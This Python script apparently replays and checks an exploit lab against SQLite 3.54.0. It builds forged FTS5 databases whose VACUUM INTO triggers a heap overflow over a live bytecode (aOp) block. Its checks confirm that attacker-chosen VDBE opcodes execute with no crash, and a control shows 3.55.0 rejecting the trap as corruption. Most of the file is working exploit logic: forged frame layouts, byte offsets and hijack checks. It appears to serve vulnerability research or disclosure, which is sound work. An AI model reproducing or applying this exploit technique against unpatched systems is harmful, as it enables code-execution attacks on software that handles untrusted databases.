#!/usr/bin/env python3
"""analyze.py - full replay of the issue4-gen lab (Linux x86_64, SQLite 3.54.0).

 1. model self-checks (S length 2024, varints, walk, colset, input length,
    exact callback simulation, forged VdbeOp/Mem frame, freeP4-safe p4type);
 2. builds the forged databases (gen.py) for 4 cases:
      int2  : aOp slots = Integer(p1=2,p2=1) ; ResultRow(p1=1,p2=1) ; Halt
      int4  : same with p1=4 (steers iPg=2)
      halt  : aOp slot 0 = Halt(p1=0,p2=0)
      naive : int2 with aVar[0] left all-zero (control: bind sees a changed
              value -> p->expired=1 -> reprepare, no execution)
 3. runs sim_i4 (READONLY VACUUM INTO, simulated XZone, NB_DBG/NB_WATCH),
    saves filtered logs (logs/<tag>_sim.txt) and checks:
      - overflow 1000 o into the live pIdxSelect aOp block (req 1000);
      - first seek reprepares (NBEXP) -> new aOp sits right after the reused
        out block; the overflow writes S[1024..2024) over it;
      - second seek: expired=0 (forged aVar[0] = {u.i=1, flags=MEM_Int} makes
        sqlite3_bind_int64(1,1) a no-op value; expmask bit 1 = param 2 only),
        NBOP traces OP_Integer / OP_ResultRow (or OP_Halt) from that block;
      - step result val / rc, VACUUM rc=0, no crash, pwn row count in the
        compacted output DB (3 / 2 / 3);
 4. 3.55.0 control: VACUUM on the int2 trapped DB -> "fts5: corruption".

Output: "ok ..." / "FAIL ..." lines; exit 0 if all checks pass.
Usage: python3 tools/analyze.py   (WORK=/tmp/issue4-gen)
"""
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TOOLS = os.path.join(HERE, "tools")
W = os.environ.get("WORK", "/tmp/issue4-gen")
RUN = os.path.join(W, "run")
LOGS = os.path.join(HERE, "logs")
SIM = os.path.join(W, "sim_i4")
CLI = os.path.join(W, "sq354")
CLI5 = os.path.join(W, "sq355")
sys.path.insert(0, TOOLS)
import model  # noqa: E402
import gen  # noqa: E402

os.makedirs(LOGS, exist_ok=True)
os.makedirs(RUN, exist_ok=True)
fails = 0


def ok(cond, msg):
    global fails
    print(("ok   " + msg) if cond else ("FAIL " + msg))
    if not cond:
        fails += 1


def filtered(text):
    out = []
    for line in text.splitlines():
        if line.startswith("[T4] cb "):
            continue
        out.append(line)
    return "\n".join(out) + "\n"


def run_sim(tag, dbfile, outdb):
    env = dict(os.environ, NB_DBG="1", NB_REPORT="1", NB_WATCH="1")
    r = subprocess.run([SIM, "run", dbfile, outdb], text=True,
                       capture_output=True, env=env, timeout=120)
    out = (r.stdout or "") + (r.stderr or "")
    open(os.path.join(LOGS, tag + "_sim.txt"), "w").write(filtered(out))
    return r.returncode, out


def pwn_rows(outdb):
    script = ".dbconfig defensive off\n.dbconfig writable_schema on\nSELECT count(*) FROM pwn;\n"
    r = subprocess.run([CLI, outdb], input=script, text=True, capture_output=True, timeout=30)
    lines = [ln for ln in (r.stdout or "").splitlines() if re.fullmatch(r"\d+", ln)]
    return int(lines[-1]) if lines else -1


def check_model():
    """Checks on the output stream S and the forged frame (no binary)."""
    d = model.design(p1_val=2)
    S = d["S"]
    w_end, ws, ds = model.walk(S)
    C = sorted(set(ws))
    inp, _ = model.build_input(S, C)
    out, _, _ = model.simulate(inp, set(C))
    n9 = sum(1 for _d, ln in ds if ln == 9)
    ok(len(S) == 2024 and len(ds) == 616 and n9 == 176,
       "modele int2 : S=2024 o, 616 varints dont 176 de 9 o (ff*8 xx)")
    ok(min(ws) == 0 and max(ws) == 124 and w_end == 49 and 1 not in C,
       "modele int2 : marche w 0..124 (fin 49), C=120 colonnes, 1 hors colset")
    ok(len(C) == 120 and max(C) == 124,
       "modele int2 : colset de 120 colonnes (c0..c124, 1 absent), nCol=128 > 100")
    ok(len(inp) == 792 and out == S,
       "modele int2 : poslist d'entree 792 o <= 1016 ; callback simule == S")
    ok(len(gen.leaf_block(inp)) == 807 and int.from_bytes(gen.leaf_block(inp)[:4], "big") == 806,
       "modele int2 : bloc feuille forge 807 o (szLeaf=806, nPos*2=1584)")
    # forged frame T (S[1888:2024])
    T = S[1024 + 864:1024 + 1000]
    mem0 = T[24:80]
    mem1 = T[80:136]
    u0 = int.from_bytes(mem0[0:8], "little")
    flags0 = int.from_bytes(mem0[20:22], "little")
    db0 = int.from_bytes(mem0[24:32], "little")
    szm0 = int.from_bytes(mem0[32:36], "little")
    ok(u0 == 1 and flags0 == 0x0004 and szm0 == 0 and db0 == 0x600000000000,
       "cadre : aVar[0] = {u.i=1 (segid), flags=MEM_Int, szMalloc=0, db=0x600000000000}")
    ok(mem1[20:22] == b"\x00\x00" and mem1[24:32] == db0.to_bytes(8, "little"),
       "cadre : aVar[1] flags=0, szMalloc=0, db=0x600000000000 (Mem sain)")
    ok(T[0:24] == b"\x00" * 24,
       "cadre : apCsr[0..2] = 0 (24 o) -> closeAllCursors sans curseur")
    A = d["A"]
    ok(A[0] == 72 and A[40] == 85 and A[80] == 71,
       "cadre : slots 0/1/2 = OP_Integer(72), OP_ResultRow(85), OP_Halt(71)")
    # slots 3..17 live in B (S[1024+120 : 1024+720]); vdbeFreeOpArray iterates
    # the 18 slots and calls freeP4 only when p4type <= P4_FREE_IF_LE (-7).
    Tf = S[1024 + 120:1024 + 720]
    ok(all(Tf[i * 40] == 0x05 and Tf[i * 40 + 1] == 0xFF for i in range(15)),
       "cadre : slots 3..17 = cycles [05 ff*9] -> opcode 5, p4type=0xFF (P4_STATIC=-1 > -7 : freeP4 non appele)")
    ok(all(A[i * 40 + 1] == 0 for i in range(3)),
       "cadre : slots 0..2 p4type=0 (P4_NOTUSED) -> freeP4 non appele non plus")
    # other variants
    for tag, kw in (("int4", dict(p1_val=4)), ("halt", dict(mode="halt")),
                    ("naive", dict(naive=True))):
        dd = model.design(**kw)
        rr = model.report(dd, verbose=False)
        ok(rr["ok"] and len(dd["S"]) == 2024,
           "modele %s : S=2024 o, poslist=%d o, simulation==S" % (tag, len(rr["input"])))
        # freeP4 safety for all 4 designs: p4type byte of slots 0..17 must be
        # > P4_FREE_IF_LE (-7), so vdbeFreeOpArray/freeP4 never dereferences p4
        TT = dd["S"][1024:1024 + 720]
        worst = min(int.from_bytes(TT[i * 40 + 1:i * 40 + 2], "little", signed=True)
                    for i in range(18))
        ok(worst > -7,
           "modele %s : p4type min des slots 0..17 = %d (> -7 : freeP4 non appele)" % (tag, worst))
    # halt: slot 0 = Halt
    Ah = model.design(mode="halt")["A"]
    ok(Ah[0] == 71 and len(Ah) == 120,
       "modele halt : slot 0 = OP_Halt(71), slots 1..2 = 8 cycles [05 ff*9]")
    # naive: aVar[0] zero
    Tn = model.design(naive=True)["S"][1888:2024]
    ok(Tn[24 + 0:24 + 8] == b"\x00" * 8 and Tn[24 + 20:24 + 22] == b"\x00\x00",
       "modele naive : aVar[0] = {u.i=0, flags=0} (controle : expired=1)")


def nbseek_posts(out):
    posts = []
    for ln in out.splitlines():
        m = re.search(r"NBSEEK post p=0x[0-9a-f]+ vdbe=0x[0-9a-f]+ rc=(-?\d+) val=(-?\d+) iPg=(-?\d+) bDlidx=(\d+)", ln)
        if m:
            posts.append(tuple(int(x) for x in m.groups()))
    return posts


def nbseek_pres(out):
    pres = []
    for ln in out.splitlines():
        m = re.search(r"NBSEEK pre p=0x[0-9a-f]+ vdbe=(0x[0-9a-f]+) aOp=(0x[0-9a-f]+) .*?expmask=([0-9a-f]+) smimask=([0-9a-f]+) expired=(\d+)", ln)
        if m:
            pres.append((m.group(1), int(m.group(2), 16), int(m.group(3), 16),
                         int(m.group(4), 16), int(m.group(5))))
    return pres


def first_overflow(out):
    m = re.search(r"XZOVERFLOW rowid=1 out\.p=(0x[0-9a-f]+) out\.n=(\d+) nSpace=(\d+) "
                  r"block=(\d+) .*?bidx=(-?\d+) len=(\d+) write_end=(\d+) "
                  r"beyond_block=(-?\d+) src_head=([0-9a-f]+)", out)
    if not m:
        return None
    pos = m.end()
    n = re.search(r"XZREPORT next seq=\d+ alive=(\d+) ptr=(0x[0-9a-f]+) req=(\d+) "
                  r"block=(\d+) .*?head=([0-9a-f]+)", out[pos:pos + 3000])
    return {"outp": int(m.group(1), 16), "outn": int(m.group(2)),
            "beyond": int(m.group(8)), "src_head": m.group(9),
            "next": (int(n.group(1)), int(n.group(2), 16), int(n.group(3)), n.group(5)) if n else None}


def check_case(tag, args, exp_val=None, exp_rc=100, exp_rows=3, exp_nbexp=1,
               exp_nbop=True, exp_p1=None, naive=False):
    db = os.path.join(RUN, tag + ".db")
    d = model.design(**args)
    dhex = d["S"][1024:1024 + 32].hex()
    resc = gen.build(db, CLI, ncol=128, twice=True, verbose=False,
                     p1=args.get("p1_val", 2), mode=args.get("mode", "int"),
                     naive=args.get("naive", False))
    ok(os.path.exists(db + "_vac.db"), "%s : base + base piegee _vac.db construites" % tag)
    rc, out = run_sim(tag, db + "_vac.db", os.path.join(RUN, "out_" + tag + ".db"))
    fo = first_overflow(out)
    ok(fo is not None and fo["outn"] == 1024 and fo["beyond"] == 1000,
       "%s : 1er XZOVERFLOW out.n=1024, 1000 o ecrits hors du bloc" % tag)
    if not fo:
        return
    ok(fo["src_head"] == dhex,
       "%s : src_head == S[1024:1056] (debut du cadre aOp forge)" % tag)
    nxt = fo["next"]
    ok(nxt is not None and nxt[0] == 1 and nxt[2] == 1000,
       "%s : voisin vivant req=1000 (bloc 1024) = aOp pIdxSelect" % tag)
    ok(nxt is not None and nxt[3] == dhex,
       "%s : tete du voisin == S[1024:1056] apres debordement" % tag)
    nexp = out.count("NBEXP ")
    ok(nexp == exp_nbexp,
       "%s : NBEXP (reprepare sur expired) = %d (attendu %d)" % (tag, nexp, exp_nbexp))
    posts = nbseek_posts(out)
    ok(len(posts) == 2 and posts[0] == (100, 2, 1, 0),
       "%s : 1er seek (avant debordement) rc=100 val=2 iPg=1 (statement normal)" % tag)
    pres = nbseek_pres(out)
    if len(pres) == 2 and nxt is not None:
        ok(pres[1][1] == nxt[1],
           "%s : 2e seek (apres debordement) pointe sur le bloc ecrase aOp=%#x" % (tag, nxt[1]))
        if exp_nbexp == 1:
            ok(pres[1][4] == 0,
               "%s : 2e seek expired=0 (aVar[0] forge = MEM_Int 1 == segid, bind_int(1,1) sans effet)" % tag)
        else:
            ok(pres[1][4] == 1, "%s : 2e seek expired=1 (controle naif)" % tag)
    nbo = re.findall(r"NBOP n=\d+ aOp=(0x[0-9a-f]+) slot=(\d+) op=(\d+) p4t=(-?\d+) p5=(\d+) p1=(-?\d+) p2=(-?\d+) p3=(-?\d+)", out)
    if exp_nbop:
        ok(nxt is not None and len(nbo) >= 2 and int(nbo[0][0], 16) == nxt[1],
           "%s : NBOP : opcodes executes depuis le bloc aOp ecrase" % tag)
        if len(nbo) >= 2:
            ok(nbo[0][2] == "72" and int(nbo[0][5]) == exp_p1 and int(nbo[0][6]) == 1,
               "%s : slot 0 = OP_Integer p1=%d p2=1" % (tag, exp_p1))
            ok(nbo[1][1] == "1" and nbo[1][2] == "85" and int(nbo[1][5]) == 1 and int(nbo[1][6]) == 1,
               "%s : slot 1 = OP_ResultRow p1=1 p2=1" % tag)
    elif exp_rc == 101:
        ok(nxt is not None and len(nbo) >= 1 and int(nbo[0][0], 16) == nxt[1]
           and nbo[0][2] == "71" and int(nbo[0][5]) == 0,
           "%s : NBOP : slot 0 = OP_Halt p1=0 execute depuis le bloc ecrase" % tag)
    else:
        ok(len(nbo) == 0, "%s : NBOP = 0 (aucun opcode forge execute)" % tag)
    if len(posts) == 2:
        o = posts[1]
        if exp_rc == 100:
            ok(o[0] == 100 and o[1] == exp_val and o[2] == exp_val >> 1 and o[3] == (exp_val & 1),
               "%s : 2e sqlite3_step rc=100 val=%d iPg=%d (valeur choisie par le programme forge)" % (tag, exp_val, exp_val >> 1))
        elif naive:
            ok(o[0] == 101 and o[1] == -1,
               "%s : 2e sqlite3_step rc=101 (reprepare -> statement propre, aucun opcode forge)" % tag)
        else:
            ok(o[0] == 101 and o[1] == -1,
               "%s : 2e sqlite3_step rc=101 (SQLITE_DONE via OP_Halt)" % tag)
    ok("SIMSEGV" not in out and rc == 0,
       "%s : aucun SIGSEGV, sim_i4 rc=0" % tag)
    ok(("VACUUM main INTO" in out) and ("rc=0 extended=0" in out),
       "%s : VACUUM main INTO rc=0" % tag)
    rows = pwn_rows(os.path.join(RUN, "out_" + tag + ".db"))
    ok(rows == exp_rows,
       "%s : table pwn de la base compactee = %d ligne(s) (attendu %d)" % (tag, rows, exp_rows))


def check_assert():
    """Same int2 run with assert() enabled (no -DNDEBUG)."""
    env = dict(os.environ, NB_DBG="1", NB_REPORT="1", NB_WATCH="1")
    dbf = os.path.join(RUN, "int2.db_vac.db")
    outdb = os.path.join(RUN, "out_int2_assert.db")
    sim_a = os.path.join(W, "sim_i4_assert")
    if not os.path.exists(sim_a):
        ok(False, "assert : sim_i4_assert absent")
        return
    r = subprocess.run([sim_a, "run", dbf, outdb], text=True, capture_output=True,
                       env=env, timeout=120)
    out = (r.stdout or "") + (r.stderr or "")
    open(os.path.join(LOGS, "int2_assert_sim.txt"), "w").write(filtered(out))
    nbo = re.findall(r"NBOP n=\d+ aOp=0x[0-9a-f]+ slot=(\d+) op=(\d+) p4t=(-?\d+) p5=\d+ p1=(-?\d+) p2=(-?\d+)", out)
    posts = nbseek_posts(out)
    ok(r.returncode == 0 and "SIMSEGV" not in out and "Assertion" not in out,
       "assert : build sans -DNDEBUG -> aucune assertion, rc=0")
    ok(len(nbo) >= 2 and nbo[0][1] == "72" and nbo[1][1] == "85"
       and len(posts) == 2 and posts[1] == (100, 2, 1, 0),
       "assert : memes opcodes forges executes (Integer, ResultRow) et step rc=100 val=2")
    ok("rc=0 extended=0" in out, "assert : VACUUM main INTO rc=0")


def check_control355():
    vac = os.path.join(RUN, "int2.db_vac.db")
    outdb = os.path.join(RUN, "out355.db")
    if os.path.exists(outdb):
        os.remove(outdb)
    r = subprocess.run([CLI5, vac, "VACUUM main INTO '%s';" % outdb],
                       text=True, capture_output=True, timeout=60)
    txt = (r.stdout or "") + (r.stderr or "")
    ok("corruption in table" in txt,
       "controle 3.55.0 : VACUUM rejete -> %s" % (txt.strip().splitlines()[-1] if txt.strip() else "(vide)"))
    ok(r.returncode != 0, "controle 3.55.0 : rc=%d != 0" % r.returncode)


def main():
    check_model()
    check_case("int2", dict(p1_val=2), exp_val=2, exp_rc=100, exp_rows=3, exp_p1=2)
    check_case("int4", dict(p1_val=4), exp_val=4, exp_rc=100, exp_rows=2, exp_p1=4)
    check_case("halt", dict(mode="halt"), exp_val=None, exp_rc=101, exp_rows=3, exp_nbop=False)
    check_case("naive", dict(p1_val=2, naive=True), exp_val=None, exp_rc=None,
               exp_rows=3, exp_nbexp=2, exp_nbop=False, naive=True)
    check_assert()
    check_control355()
    print()
    if fails:
        print("== %d FAIL" % fails)
        return 1
    print("== ALL OK")
    return 0


if __name__ == "__main__":
    sys.exit(main())
